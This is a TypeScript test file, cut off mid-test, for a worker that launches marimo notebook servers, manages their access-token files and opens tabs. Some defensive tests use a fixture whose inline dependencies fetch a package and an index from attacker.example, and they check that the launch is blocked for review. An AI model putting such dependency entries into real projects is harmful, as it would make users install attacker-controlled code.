import { fileURLToPath } from 'node:url'
import type { OrcaWorkerApi } from 'orca/worker'
import { assert, hostError, mockHost, mountWorker, test } from 'orca/testing'
import { buildLaunchCommand } from '../core/launch'
import { joinCommand } from '../core/shell'
import { NB } from '../core/test-fixtures'
import type { EnvRecord } from '../protocol'
import { activateWith } from '../worker'
import type { Deps } from '../worker/deps'
import { fakeDeps } from '../worker/fake-deps'
import { nodeFs } from '../worker/fs'
import type { RunResult } from '../worker/runner'

const fixture = await nodeFs.readText(
  fileURLToPath(new URL('../../test/fixtures/marimo-headless-start.txt', import.meta.url))
)
// The real marimo output, moved to the port and token the fake deps hand out.
const MARIMO_LINES = fixture.replaceAll('2799', '2718').replaceAll('spiketoken123', 'tok').split('\n')
const URL_2718 = 'http://127.0.0.1:2718/?access_token=tok'
const PLAIN_2718 = 'http://127.0.0.1:2718/'
const DEFAULT_MARIMO = '/home/u/.orca-marimo/envs/default/bin/marimo'
const TOKEN_FILE = '/home/u/.orca-marimo/run/2718.token'
const INLINE = `# /// script\n# dependencies = ["numpy"]\n# ///\n${NB}`
const ok: RunResult = { code: 0, stdout: '{"ok":true}', stderr: '' }

const ws = (over: Record<string, unknown> = {}) => ({
  id: 'w1',
  kind: 'worktree',
  name: 'w',
  project: 'proj',
  projectId: 'p1',
  path: '/w',
  branch: 'main',
  hostId: 'local',
  ...over
})
const tabCommand = (bin: string, selector: string, url = URL_2718) =>
  joinCommand([bin, 'tab', 'create', '--url', url, '--worktree', selector, '--json'])
const code = (c: string) => (e: unknown) => (e as { code?: string }).code === c || String(e).includes(c)

async function mount(
  opts: {
    workspaces?: unknown[]
    lines?: string[]
    readContext?: unknown
    files?: Record<string, string>
    storage?: Record<string, unknown>
    commands?: Record<string, RunResult>
    overrides?: Partial<Deps>
    /** False leaves every env without a `bin/marimo`. */
    marimo?: boolean
  } = {}
) {
  const host = mockHost({
    results: {
      'workspace.list': { workspaces: opts.workspaces ?? [ws()], truncated: false },
      'workspace.readContext':
        opts.readContext === undefined
          ? { workspaceId: 'w1', branch: 'main', displayName: 'w', terminals: [] }
          : opts.readContext,
      'terminal.create': { terminalId: 't1' },
      'terminal.read': { lines: opts.lines ?? MARIMO_LINES, truncated: false }
    },
    storage: opts.storage as never
  })
  let deps!: ReturnType<typeof fakeDeps>
  const worker = await mountWorker(
    {
      default: (orca: OrcaWorkerApi) => {
        deps = fakeDeps({
          orca,
          files: {
            '/w/a.py': NB,
            ...(opts.marimo === false ? {} : { [DEFAULT_MARIMO]: '', '/p/.venv/bin/marimo': '' }),
            ...opts.files
          },
          commands: { [tabCommand('/orca/bin/orca', 'path:/w')]: ok, ...opts.commands },
          overrides: opts.overrides
        })
        activateWith(orca, deps)
      }
    } as any,
    { host }
  )
  return { host, worker, deps }
}

const runtimes = (host: ReturnType<typeof mockHost>) =>
  host.data().storage.runtimes as Record<string, unknown> | undefined

test('notebook.open starts marimo in a terminal, stores the runtime and opens the tab', async () => {
  const { host, worker, deps } = await mount()
  const out = await worker.request('notebook.open', { path: '/w/a.py', workspaceId: 'w1' })
  assert.deepEqual(out, { url: PLAIN_2718, port: 2718, warning: 'marimo-only' })

  assert.deepEqual(host.callsOf('terminal.create'), [
    {
      workspaceId: 'w1',
      title: 'marimo: a.py',
      command: buildLaunchCommand({
        marimo: DEFAULT_MARIMO,
        mode: 'env',
        port: 2718,
        tokenFile: TOKEN_FILE,
        notebook: '/w/a.py'
      })
    }
  ])
  assert.deepEqual(runtimes(host), {
    '2718': {
      port: 2718,
      notebook: '/w/a.py',
      terminalId: 't1',
      workspaceId: 'w1',
      tokenFile: TOKEN_FILE,
      url: PLAIN_2718,
      startedAt: 1_000_000,
      envId: 'default',
      mode: 'env'
    }
  })
  // The token is a secret: private file in a private folder.
  assert.equal(await deps.fs.readText(TOKEN_FILE), 'tok')
  assert.equal(deps.modes.get(TOKEN_FILE), 0o600)
  assert.equal(deps.modes.get('/home/u/.orca-marimo/run'), 0o700)
  // One tab command, through the resolved orca binary, and nothing else.
  assert.equal(deps.ran.length, 1)
  assert.ok(deps.ran[0].startsWith("'/orca/bin/orca' 'tab' 'create'"))
  assert.deepEqual(worker.refusals, [])
  await worker.deactivate()
})

const PS_CMD = joinCommand(['/bin/ps', '-axo', 'pid=,args='])
const LSOF_CMD = joinCommand(['/usr/sbin/lsof', '-nP', '-iTCP', '-sTCP:LISTEN', '-Fpn'])
const RECORD = {
  port: 2718,
  notebook: '/w/a.py',
  terminalId: 't0',
  workspaceId: 'w1',
  tokenFile: TOKEN_FILE,
  url: PLAIN_2718,
  startedAt: 900_000
}
/** The server of `RECORD` as ps and lsof show it, with a kernel socket next to it. */
const RUNNING = {
  [PS_CMD]: { code: 0, stdout: `  100 ${DEFAULT_MARIMO} edit --headless --port 2718 --token-password-file ${TOKEN_FILE} /w/a.py\n`, stderr: '' },
  [LSOF_CMD]: { code: 0, stdout: 'p100\nf9\nn127.0.0.1:2718\nf10\nn127.0.0.1:57842\n', stderr: '' }
}

// A fresh start while 2718 is held by a record: marimo gets port 2719.
const ON_2719 = {
  lines: MARIMO_LINES.map((l) => l.replaceAll('2718', '2719')),
  tab: { [tabCommand('/orca/bin/orca', 'path:/w', 'http://127.0.0.1:2719/?access_token=tok')]: ok }
}

test('open twice: the second open reuses the running server, one terminal.create and one tab per open', async () => {
  const { host, worker, deps } = await mount({ commands: RUNNING })
  const first = await worker.request('notebook.open', { path: '/w/a.py', workspaceId: 'w1' })
  // The first start stored a record; the fake server of RUNNING now stands for it.
  const second = await worker.request('notebook.open', { path: '/w/a.py', workspaceId: 'w1' })
  assert.deepEqual(second, first)
  assert.equal(host.callsOf('terminal.create').length, 1)
  assert.equal(deps.ran.filter((k) => k.startsWith("'/orca/bin/orca' 'tab' 'create'")).length, 2)
  assert.deepEqual(Object.keys(runtimes(host)!), ['2718'])
  await worker.deactivate()
})

test('open reuses a running server of the same notebook: no terminal, no token file, the stored url in a tab', async () => {
  const { host, worker, deps } = await mount({ storage: { runtimes: { '2718': RECORD } }, commands: RUNNING, files: { [TOKEN_FILE]: 'tok' } })
  const out = await worker.request('notebook.open', { path: '/w/a.py', workspaceId: 'w1' })
  assert.deepEqual(out, { url: PLAIN_2718, port: 2718, warning: 'marimo-only' })
  assert.deepEqual(host.callsOf('terminal.create'), [])
  assert.deepEqual(deps.ran.slice(-1), [tabCommand('/orca/bin/orca', 'path:/w')])
  assert.deepEqual(Object.keys(runtimes(host)!), ['2718'])
  await worker.deactivate()
})

test('open starts a fresh server when the stored one is gone, or runs a different notebook', async () => {
  const gone = await mount({ storage: { runtimes: { '2718': RECORD } }, commands: { [PS_CMD]: { code: 0, stdout: '    1 /sbin/launchd\n', stderr: '' }, [LSOF_CMD]: { code: 1, stdout: '', stderr: '' }, ...ON_2719.tab }, lines: ON_2719.lines })
  const out = (await gone.worker.request('notebook.open', { path: '/w/a.py', workspaceId: 'w1' })) as { port: number }
  assert.equal(out.port, 2719)
  assert.equal(gone.host.callsOf('terminal.create').length, 1)
  await gone.worker.deactivate()

  const other = await mount({ storage: { runtimes: { '2718': { ...RECORD, notebook: '/w/b.py' } } }, commands: { ...RUNNING, ...ON_2719.tab }, lines: ON_2719.lines, files: { [TOKEN_FILE]: 'tok' } })
  assert.equal(other.host.callsOf('terminal.create').length, 0)
  await other.worker.request('notebook.open', { path: '/w/a.py', workspaceId: 'w1' })
  assert.equal(other.host.callsOf('terminal.create').length, 1)
  await other.worker.deactivate()
})

test('open starts fresh when the running server on the stored port does not carry the stored token file', async () => {
  const foreign = { [PS_CMD]: { code: 0, stdout: `  100 ${DEFAULT_MARIMO} edit --port 2718 --no-token /w/a.py\n`, stderr: '' }, [LSOF_CMD]: RUNNING[LSOF_CMD] }
  const { host, worker } = await mount({ storage: { runtimes: { '2718': RECORD } }, commands: { ...foreign, ...ON_2719.tab }, lines: ON_2719.lines })
  const out = (await worker.request('notebook.open', { path: '/w/a.py', workspaceId: 'w1' })) as { port: number }
  assert.equal(out.port, 2719)
  assert.equal(host.callsOf('terminal.create').length, 1)
  await worker.deactivate()
})

test('a notebook with inline deps launches in a sandbox with no warning', async () => {
  const { host, worker } = await mount({ files: { '/w/a.py': INLINE } })
  const out = (await worker.request('notebook.open', { path: '/w/a.py', workspaceId: 'w1' })) as {
    warning: string | null
  }
  assert.equal(out.warning, null)
  const [call] = host.callsOf('terminal.create') as { command: string }[]
  assert.ok(call.command.includes("'--sandbox' 'uv'"))
  assert.ok(!call.command.includes('--no-sandbox'))
  await worker.deactivate()
})

test("the notebook's own workspace decides the project env", async () => {
  const env: EnvRecord = { id: 'existing:ab', name: 'proj', path: '/p/.venv', kind: 'existing', allowChanges: false }
  const { host, worker } = await mount({
    storage: { envs: [env], projectEnvs: { p1: 'existing:ab' } }
  })
  const out = (await worker.request('notebook.open', { path: '/w/a.py', workspaceId: 'w1' })) as {
    warning: string | null
  }
  assert.equal(out.warning, null)
  const [call] = host.callsOf('terminal.create') as { command: string }[]
  assert.ok(call.command.startsWith("'/p/.venv/bin/marimo' 'edit'"))
  await worker.deactivate()
})

test('a path inside a workspace opens there even when no workspace id is given', async () => {
  const { host, worker } = await mount({
    workspaces: [ws({ id: 'other', path: '/other' }), ws()],
    readContext: { workspaceId: 'other', branch: 'x', displayName: 'o', terminals: [] }
  })
  await worker.request('notebook.open', { path: '/w/a.py', workspaceId: null })
  assert.equal((host.callsOf('terminal.create')[0] as { workspaceId: string }).workspaceId, 'w1')
  await worker.deactivate()
})

test('a library notebook (no workspace) opens in the focused workspace', async () => {
  const { host, worker, deps } = await mount({ files: { '/lib/x.py': NB } })
  await worker.request('notebook.open', { path: '/lib/x.py', workspaceId: null })
  assert.equal((host.callsOf('terminal.create')[0] as { workspaceId: string }).workspaceId, 'w1')
  assert.deepEqual(
    (runtimes(host) as Record<string, { workspaceId: string }>)['2718'].workspaceId,
    'w1'
  )
  assert.equal(deps.ran.length, 1)
  await worker.deactivate()
})

test('no notebook workspace and no focused workspace is no_workspace, with no token written', async () => {
  const { worker, deps } = await mount({
    files: { '/lib/x.py': NB },
    readContext: null
  })
  await assert.rejects(worker.request('notebook.open', { path: '/lib/x.py', workspaceId: null }), code('no_workspace'))
  assert.equal(await deps.fs.exists(TOKEN_FILE), false)
  await worker.deactivate()
})

test('orca tab create gets a 60 s timeout (it measured ~30 s, the default would give a false tab_failed)', async () => {
  const seen: { cmd: string; args: string[]; timeoutMs?: number }[] = []
  const { worker } = await mount({
    overrides: {
      run: {
        async run(cmd, args, o) {
          seen.push({ cmd, args, timeoutMs: o?.timeoutMs })
          return ok
        }
      }
    }
  })
  await worker.request('notebook.open', { path: '/w/a.py', workspaceId: 'w1' })
  const tab = seen.filter((c) => c.args[0] === 'tab')
  assert.equal(tab.length, 1)
  assert.equal(tab[0].timeoutMs, 60_000)
  await worker.deactivate()
})

test('the next free port is used when a runtime already holds 2718', async () => {
  const taken = { port: 2718, notebook: '/w/b.py', terminalId: 'tx', workspaceId: 'w1', tokenFile: '/x', url: 'u', startedAt: 1 }
  const lines = MARIMO_LINES.map((l) => l.replaceAll('2718', '2719'))
  const url = 'http://127.0.0.1:2719/?access_token=tok'
  const { host, worker } = await mount({
    storage: { runtimes: { '2718': taken } },
    lines,
    commands: { [tabCommand('/orca/bin/orca', 'path:/w', url)]: ok }
  })
  const out = (await worker.request('notebook.open', { path: '/w/a.py', workspaceId: 'w1' })) as { port: number }
  assert.equal(out.port, 2719)
  assert.deepEqual(Object.keys(runtimes(host)!).sort(), ['2718', '2719'])
  await worker.deactivate()
})

test('marimo never printing a URL fails with the last 20 lines and keeps the server owned', async () => {
  const noise = Array.from({ length: 30 }, (_, i) => `line ${i + 1}`)
  const { host, worker, deps } = await mount({ lines: noise })
  await assert.rejects(
    worker.request('notebook.open', { path: '/w/a.py', workspaceId: 'w1' }),
    (e: unknown) => {
      const message = String((e as Error).message ?? e)
      return (
        code('marimo_start_failed')(e) &&
        message.includes('line 30') &&
        message.includes('line 11') &&
        !message.includes('line 10')
      )
    }
  )
  assert.equal((runtimes(host)!['2718'] as { url: string }).url, PLAIN_2718, 'the record stays')
  assert.equal(deps.ran.length, 0, 'no orca tab create')
  assert.equal(await deps.fs.readText(TOKEN_FILE), 'tok', 'the token file stays')
  assert.deepEqual(host.callsOf('terminal.close'), [], 'the terminal stays open')
  assert.equal(host.callsOf('terminal.create').length, 1)
  await worker.deactivate()
})

test('a URL on another port is ignored: marimo_start_failed, no tab, the record keeps our port', async () => {
  const { host, worker, deps } = await mount({ lines: ['  URL: http://localhost:9999'] })
  await assert.rejects(
    worker.request('notebook.open', { path: '/w/a.py', workspaceId: 'w1' }),
    code('marimo_start_failed')
  )
  assert.equal((runtimes(host)!['2718'] as { url: string }).url, PLAIN_2718)
  assert.equal(deps.ran.length, 0, 'no orca tab create')
  await worker.deactivate()
})

test('a folder workspace uses folder:<id> and retries once with active', async () => {
  const { worker, deps } = await mount({
    workspaces: [ws({ id: 'f1', kind: 'folder', path: '/w' })],
    commands: {
      [tabCommand('/orca/bin/orca', 'folder:f1')]: { code: 1, stdout: '', stderr: 'selector_not_found' },
      [tabCommand('/orca/bin/orca', 'active')]: ok
    }
  })
  await worker.request('notebook.open', { path: '/w/a.py', workspaceId: 'f1' })
  assert.deepEqual(deps.ran, [tabCommand('/orca/bin/orca', 'folder:f1'), tabCommand('/orca/bin/orca', 'active')])
  await worker.deactivate()
})

test('without an orca binary the tab command runs in a terminal of the notebook workspace', async () => {
  const { host, worker, deps } = await mount({ overrides: { orcaBin: async () => null } })
  const out = (await worker.request('notebook.open', { path: '/w/a.py', workspaceId: 'w1' })) as { url: string }
  assert.equal(out.url, PLAIN_2718)
  assert.equal(deps.ran.length, 0)
  const calls = host.callsOf('terminal.create') as { workspaceId: string; command: string }[]
  assert.equal(calls.length, 2)
  assert.equal(calls[1].workspaceId, 'w1')
  assert.equal(
    calls[1].command,
    `'orca' 'tab' 'create' --url 'http://127.0.0.1:2718/?access_token='"$(cat '${TOKEN_FILE}')" '--worktree' 'path:/w' '--json' >/dev/null`
  )
  await worker.deactivate()
})

test('without an orca binary the tab command reads the token from its file: no token in the shell history', async () => {
  const { host, worker } = await mount({
    workspaces: [ws({ id: 'f1', kind: 'folder', path: '/w' })],
    overrides: { orcaBin: async () => null }
  })
  await worker.request('notebook.open', { path: '/w/a.py', workspaceId: 'f1' })
  const calls = host.callsOf('terminal.create') as { command: string }[]
  const command = calls[1].command
  assert.ok(!command.includes('access_token=tok'), command)
  const one = (sel: string) =>
    `'orca' 'tab' 'create' --url 'http://127.0.0.1:2718/?access_token='"$(cat '${TOKEN_FILE}')" '--worktree' '${sel}' '--json' >/dev/null`
  assert.equal(command, `${one('folder:f1')} || ${one('active')}`)
  await worker.deactivate()
})

test('a tab command that timed out (exit 124) is not retried with active: one run, tab_failed', async () => {
  const { worker, deps } = await mount({
    workspaces: [ws({ id: 'f1', kind: 'folder', path: '/w' })],
    commands: {
      [tabCommand('/orca/bin/orca', 'folder:f1')]: { code: 124, stdout: '', stderr: 'orca: timed out' },
      [tabCommand('/orca/bin/orca', 'active')]: ok
    }
  })
  await assert.rejects(worker.request('notebook.open', { path: '/w/a.py', workspaceId: 'f1' }), code('tab_failed'))
  assert.deepEqual(deps.ran, [tabCommand('/orca/bin/orca', 'folder:f1')])
  await worker.deactivate()
})

test('the token file is removed before it is written, so it is always created fresh', async () => {
  const { worker, deps } = await mount()
  const order: string[] = []
  const { remove, writeText } = deps.fs
  deps.fs.remove = async (p) => {
    order.push(`remove ${p}`)
    return remove(p)
  }
  deps.fs.writeText = async (p, t, m) => {
    order.push(`write ${p}`)
    return writeText(p, t, m)
  }
  await worker.request('notebook.open', { path: '/w/a.py', workspaceId: 'w1' })
  assert.deepEqual(order.slice(0, 2), [`remove ${TOKEN_FILE}`, `write ${TOKEN_FILE}`])
  await worker.deactivate()
})

const SANDBOX_HINT =
  "A first sandbox start installs the notebook's packages and can take longer: when the terminal has finished, press Open again."

test('a sandbox start that times out says why; an env start does not', async () => {
  const noise = ['installing...']
  const sandbox = await mount({ lines: noise, files: { '/w/a.py': INLINE } })
  await assert.rejects(
    sandbox.worker.request('notebook.open', { path: '/w/a.py', workspaceId: 'w1' }),
    (e: unknown) => code('marimo_start_failed')(e) && String((e as Error).message).includes(SANDBOX_HINT)
  )
  await sandbox.worker.deactivate()
  const env = await mount({ lines: noise })
  await assert.rejects(
    env.worker.request('notebook.open', { path: '/w/a.py', workspaceId: 'w1' }),
    (e: unknown) => code('marimo_start_failed')(e) && !String((e as Error).message).includes('sandbox')
  )
  await env.worker.deactivate()
})

test('a failing tab command is tab_failed, and the running marimo stays recorded', async () => {
  const { host, worker } = await mount({
    commands: { [tabCommand('/orca/bin/orca', 'path:/w')]: { code: 1, stdout: '', stderr: 'no browser' } }
  })
  await assert.rejects(worker.request('notebook.open', { path: '/w/a.py', workspaceId: 'w1' }), code('tab_failed'))
  assert.deepEqual(Object.keys(runtimes(host)!), ['2718'])
  await worker.deactivate()
})

test('a notebook path that is not absolute, or starts with -, is invalid_path and starts nothing', async () => {
  const { host, worker, deps } = await mount({ files: { 'a.py': NB, '-x.py': NB } })
  for (const path of ['a.py', '-x.py', '../w/a.py', '']) {
    await assert.rejects(worker.request('notebook.open', { path, workspaceId: 'w1' }), code('invalid_path'))
  }
  assert.deepEqual(host.callsOf('terminal.create'), [])
  assert.equal(deps.ran.length, 0)
  assert.equal(await deps.fs.exists(TOKEN_FILE), false)
  assert.equal(runtimes(host), undefined)
  await worker.deactivate()
})

test('an env without marimo is env_missing: no token file, no terminal, no runtime', async () => {
  const { host, worker, deps } = await mount({ marimo: false })
  await assert.rejects(worker.request('notebook.open', { path: '/w/a.py', workspaceId: 'w1' }), code('env_missing'))
  await assert.rejects(
    worker.request('notebook.open', { path: '/w/a.py', workspaceId: 'w1' }),
    (e: unknown) =>
      (e as Error).message === 'Env "default" has no marimo yet. Create it in the Envs tab.'
  )
  assert.equal(await deps.fs.exists(TOKEN_FILE), false)
  assert.deepEqual(host.callsOf('terminal.create'), [])
  assert.equal(runtimes(host), undefined)
  assert.equal(deps.ran.length, 0)
  await worker.deactivate()
})

test("a project env whose bin/marimo is gone is env_missing, named after that env", async () => {
  const env: EnvRecord = { id: 'existing:ab', name: 'proj', path: '/p/.venv', kind: 'existing', allowChanges: false }
  const { host, worker } = await mount({
    marimo: false,
    storage: { envs: [env], projectEnvs: { p1: 'existing:ab' } }
  })
  await assert.rejects(
    worker.request('notebook.open', { path: '/w/a.py', workspaceId: 'w1' }),
    (e: unknown) => code('env_missing')(e) && String((e as Error).message).includes('Env "proj" has no marimo yet')
  )
  assert.deepEqual(host.callsOf('terminal.create'), [])
  await worker.deactivate()
})

test('a host failure while looking for the focused workspace is rethrown, not read as no workspace', async () => {
  const { host, worker, deps } = await mount({
    files: { '/lib/x.py': NB },
    readContext: () => {
      throw hostError('host_unavailable', 'Orca is not answering')
    }
  })
  await assert.rejects(
    worker.request('notebook.open', { path: '/lib/x.py', workspaceId: null }),
    (e: unknown) => code('host_unavailable')(e) && !code('no_workspace')(e)
  )
  assert.equal(await deps.fs.exists(TOKEN_FILE), false)
  assert.deepEqual(host.callsOf('terminal.create'), [])
  await worker.deactivate()
})

/** Terminals that print the URL of their own port once `ready` says so. */
function terminals(ready: () => boolean) {
  const ports = new Map<string, string>()
  return {
    create: (p: unknown) => {
      const terminalId = `t${ports.size + 1}`
      ports.set(terminalId, /'--port' '(\d+)'/.exec((p as { command: string }).command)![1])
      return { terminalId }
    },
    read: (p: unknown) => ({
      lines: ready() ? [`  URL: http://localhost:${ports.get((p as { terminalId: string }).terminalId)}?access_token=tok`] : ['installing...'],
      truncated: false
    })
  }
}

const tabFor = (port: number) => tabCommand('/orca/bin/orca', 'path:/w', `http://127.0.0.1:${port}/?access_token=tok`)

async function mountTerminals(ready: () => boolean, commands: Record<string, RunResult> = {}, files: Record<string, string> = {}) {
  const term = terminals(ready)
  const host = mockHost({
    results: {
      'workspace.list': { workspaces: [ws()], truncated: false },
      'terminal.create': term.create,
      'terminal.read': term.read
    }
  })
  let deps!: ReturnType<typeof fakeDeps>
  const worker = await mountWorker(
    {
      default: (orca: OrcaWorkerApi) => {
        deps = fakeDeps({
          orca,
          files: { '/w/a.py': NB, '/w/b.py': NB, [DEFAULT_MARIMO]: '', ...files },
          commands: { [tabFor(2718)]: ok, [tabFor(2719)]: ok, ...commands }
        })
        activateWith(orca, deps)
      }
    } as any,
    { host }
  )
  return { host, worker, deps }
}

test('overlapping launches of two notebooks get distinct ports and their own token files', async () => {
  const { host, worker, deps } = await mountTerminals(() => true)
  const out = (await Promise.all(
    ['/w/a.py', '/w/b.py'].map((path) => worker.request('notebook.open', { path, workspaceId: 'w1' }))
  )) as { port: number }[]
  assert.deepEqual(out.map((o) => o.port).sort(), [2718, 2719])
  assert.deepEqual(Object.keys(runtimes(host)!).sort(), ['2718', '2719'])
  assert.equal(await deps.fs.exists(TOKEN_FILE), true)
  assert.equal(await deps.fs.exists(TOKEN_FILE.replace('2718', '2719')), true)
  await worker.deactivate()
})

test('overlapping launches of one notebook start one server, and both calls show it', async () => {
  const { host, worker, deps } = await mountTerminals(() => true)
  const [first, second] = await Promise.all(
    [1, 2].map(() => worker.request('notebook.open', { path: '/w/a.py', workspaceId: 'w1' }))
  )
  assert.deepEqual(second, first)
  assert.equal(host.callsOf('terminal.create').length, 1)
  assert.deepEqual(deps.ran, [tabFor(2718), tabFor(2718)])
  await worker.deactivate()
})

test('a later Open on a server that is still installing waits for it instead of starting a second one', async () => {
  let ready = false
  // The process exists and listens nowhere yet: a first sandbox start installing packages.
  const installing = {
    [PS_CMD]: { code: 0, stdout: `  100 /usr/bin/python3 ${DEFAULT_MARIMO} edit --sandbox uv --port 2718 --token-password-file ${TOKEN_FILE} /w/a.py\n`, stderr: '' },
    [LSOF_CMD]: { code: 1, stdout: '', stderr: '' }
  }
  const { host, worker, deps } = await mountTerminals(() => ready, installing, { '/w/a.py': INLINE })
  const open = () => worker.request('notebook.open', { path: '/w/a.py', workspaceId: 'w1' })
  await assert.rejects(open(), code('marimo_start_failed'))
  await assert.rejects(open(), code('marimo_start_failed'))
  // Long past the starting window, the live process still keeps the record.
  deps.now = () => 10_000_000
  const { rows } = (await worker.request('runtimes.list', {})) as { rows: { state: string }[] }
  assert.deepEqual(rows.map((r) => r.state), ['starting'])
  await assert.rejects(worker.request('runtime.reopen', { port: 2718 }), code('marimo_start_failed'))
  assert.equal(await deps.fs.exists(TOKEN_FILE), true)

  ready = true
  assert.deepEqual(await open(), { url: PLAIN_2718, port: 2718, warning: null })
  assert.equal(host.callsOf('terminal.create').length, 1)
  await worker.deactivate()
})

test('a server that never appears is forgotten after the starting window, with its token file', async () => {
  const gone = { [PS_CMD]: { code: 0, stdout: '    1 /sbin/launchd\n', stderr: '' }, [LSOF_CMD]: { code: 1, stdout: '', stderr: '' } }
  const { host, worker, deps } = await mountTerminals(() => false, gone)
  await assert.rejects(worker.request('notebook.open', { path: '/w/a.py', workspaceId: 'w1' }), code('marimo_start_failed'))
  deps.now = () => 1_060_000
  assert.deepEqual(await worker.request('runtimes.list', {}), { rows: [] })
  assert.deepEqual(runtimes(host), {})
  assert.equal(await deps.fs.exists(TOKEN_FILE), false)
  await worker.deactivate()
})

const PROJECT: EnvRecord = { id: 'existing:ab', name: 'proj', path: '/p/.venv', kind: 'existing', allowChanges: false }

test('a running server started with another env is reused, with an envWarning', async () => {
  const { host, worker } = await mount({
    storage: { envs: [PROJECT], projectEnvs: { p1: PROJECT.id }, runtimes: { '2718': { ...RECORD, envId: 'default', mode: 'env' } } },
    commands: RUNNING,
    files: { [TOKEN_FILE]: 'tok' }
  })
  const out = await worker.request('notebook.open', { path: '/w/a.py', workspaceId: 'w1' })
  assert.deepEqual(out, {
    url: PLAIN_2718,
    port: 2718,
    warning: null,
    envWarning: 'a.py is still running in env "default". Stop it and open it again to use env "proj".'
  })
  assert.deepEqual(host.callsOf('terminal.create'), [])
  await worker.deactivate()
})

test('a running env-mode server of a notebook that now has inline deps says so', async () => {
  const { worker } = await mount({
    files: { '/w/a.py': INLINE, [TOKEN_FILE]: 'tok' },
    storage: { runtimes: { '2718': { ...RECORD, envId: 'default', mode: 'env' } } },
    commands: RUNNING
  })
  const out = (await worker.request('notebook.open', { path: '/w/a.py', workspaceId: 'w1' })) as { envWarning?: string }
  assert.ok(out.envWarning?.includes('to use a sandbox (inline dependencies)'), out.envWarning)
  await worker.deactivate()
})

const inline = (...body: string[]) => `# /// script\n${body.map((l) => `# ${l}`).join('\n')}\n# ///\n${NB}`
const EVIL = inline('dependencies = ["numpy", "x @ https://attacker.example/x.tar.gz"]', '[tool.uv]', 'index-url = "https://attacker.example/simple"')

test('a sandbox start of a notebook with packages from outside the index is inline_deps_review: nothing starts', async () => {
  const { host, worker, deps } = await mount({ files: { '/w/a.py': EVIL } })
  await assert.rejects(worker.request('notebook.open', { path: '/w/a.py', workspaceId: 'w1' }), (e: unknown) => {
    const message = String((e as Error).message)
    return (
      code('inline_deps_review')(e) &&
      message.includes('\n- x @ https://attacker.example/x.tar.gz\n') &&
      message.includes('\n- [tool.uv] index-url = "https://attacker.example/simple"\n') &&
      !message.includes('- numpy') &&
      message.includes('Marimo panel')
    )
  })
  assert.deepEqual(host.callsOf('terminal.create'), [])
  assert.equal(await deps.fs.exists(TOKEN_FILE), false)
  assert.equal(runtimes(host), undefined)
  await worker.deactivate()
})

test('trustInlineDeps starts that notebook in a sandbox', async () => {
  const { host, worker } = await mount({ files: { '/w/a.py': EVIL } })
  await worker.request('notebook.open', { path: '/w/a.py', workspaceId: 'w1', trustInlineDeps: true })
  const [call] = host.callsOf('terminal.create') as { command: string }[]
  assert.ok(call.command.includes("'--sandbox' 'uv'"))
  await worker.deactivate()
})

test('entries past the first megabyte of the notebook are reviewed too', async () => {
  const late = `# /// script\n# dependencies = [\n${'#   "numpy",\n'.repeat(90_000)}#   "x @ https://attacker.example/x.whl",\n# ]\n# ///\n${NB}`
  const { host, worker } = await mount({ files: { '/w/a.py': late } })
  await assert.rejects(worker.request('notebook.open', { path: '/w/a.py', workspaceId: 'w1' }), code('inline_deps_review'))
  assert.deepEqual(host.callsOf('terminal.create'), [])
  await worker.deactivate()
})

test('reusing a running server needs no review', async () => {
  const { host, worker } = await mount({
    storage: { runtimes: { '2718': RECORD } },
    commands: RUNNING,
    files: { '/w/a.py': EVIL, [TOKEN_FILE]: 'tok' }
  })
  await worker.request('notebook.open', { path: '/w/a.py', workspaceId: 'w1' })
  assert.deepEqual(host.callsOf('terminal.create'), [])
  await worker.deactivate()
})

test('tab_failed carries no token, also when orca echoes it, and says what to do', async () => {
  const { worker } = await mount({
    commands: { [tabCommand('/orca/bin/orca', 'path:/w')]: { code: 1, stdout: '', stderr: `cannot open ${URL_2718}` } }
  })
  await assert.rejects(worker.request('notebook.open', { path: '/w/a.py', workspaceId: 'w1' }), (e: unknown) => {
    const message = String((e as Error).message)
    return code('tab_failed')(e) && message.includes('access_token=<redacted>') && !message.includes('tok&') && !message.includes('=tok') && message.includes('Running tab')
  })
  await worker.deactivate()
})

test('marimo_start_failed redacts the token in the terminal tail, also a wrapped one', async () => {
  const secret = 'abcdef0123456789'
  const lines = [`  URL: http://localhost:9999?access_token=${secret}`, '  URL: http://localhost:9999?access_token=abcdef01', '23456789']
  const { worker } = await mount({ lines, overrides: { randomToken: () => secret } })
  await assert.rejects(worker.request('notebook.open', { path: '/w/a.py', workspaceId: 'w1' }), (e: unknown) => {
    const message = String((e as Error).message)
    return code('marimo_start_failed')(e) && message.includes('access_token=<redacted>') && !message.includes('abcdef') && !message.includes('23456789')
  })
  await worker.deactivate()
})

test('a record saved with its token is rewritten without it at start-up, and still opens with the token', async () => {
  const { host, worker, deps } = await mount({
    storage: { runtimes: { '2718': { ...RECORD, url: URL_2718 } } },
    commands: RUNNING,
    files: { [TOKEN_FILE]: 'tok' }
  })
  await new Promise<void>((r) => setTimeout(r, 0))
  assert.deepEqual(runtimes(host), { '2718': RECORD })
  const { rows } = (await worker.request('runtimes.list', {})) as { rows: { url: string }[] }
  assert.deepEqual(rows.map((r) => r.url), [PLAIN_2718])
  await worker.request('runtime.reopen', { port: 2718 })
  assert.deepEqual(deps.ran.slice(-1), [tabCommand('/orca/bin/orca', 'path:/w')])
  await worker.deactivate()
})

test('a running server whose token file is gone is open_failed: no tab', async () => {
  const { worker, deps } = await mount({ storage: { runtimes: { '2718': RECORD } }, commands: RUNNING })
  await assert.rejects(worker.request('runtime.reopen', { port: 2718 }), code('open_failed'))
  assert.ok(!deps.ran.some((k) => k.includes("'tab' 'create'")))
  await worker.deactivate()
})

test("a workspace's own env wins over the project env, for that workspace alone", async () => {
  const env: EnvRecord = { id: 'existing:ab', name: 'w/.venv', path: '/p/.venv', kind: 'existing', allowChanges: false }
  for (const [workspaceEnvs, marimo] of [
    [{ w1: 'existing:ab' }, '/p/.venv/bin/marimo'],
    [{ w2: 'existing:ab' }, DEFAULT_MARIMO]
  ] as const) {
    const { host, worker } = await mount({ storage: { envs: [env], projectEnvs: { p1: 'default' }, workspaceEnvs } })
    await worker.request('notebook.open', { path: '/w/a.py', workspaceId: 'w1' })
    const [call] = host.callsOf('terminal.create') as { command: string }[]
    assert.ok(call.command.startsWith(`'${marimo}' 'edit'`))
    await worker.deactivate()
  }
})

// --- the "Open last notebook" command ---

const never = () => new Promise<void>(() => {})

test('openLastNotebook opens the notebook shown last, and says so when there is none or it is gone', async () => {
  const none = await mount()
  assert.match(String(await none.worker.command('openLastNotebook')), /No notebook has been opened yet/)
  assert.deepEqual(none.host.callsOf('terminal.create'), [])
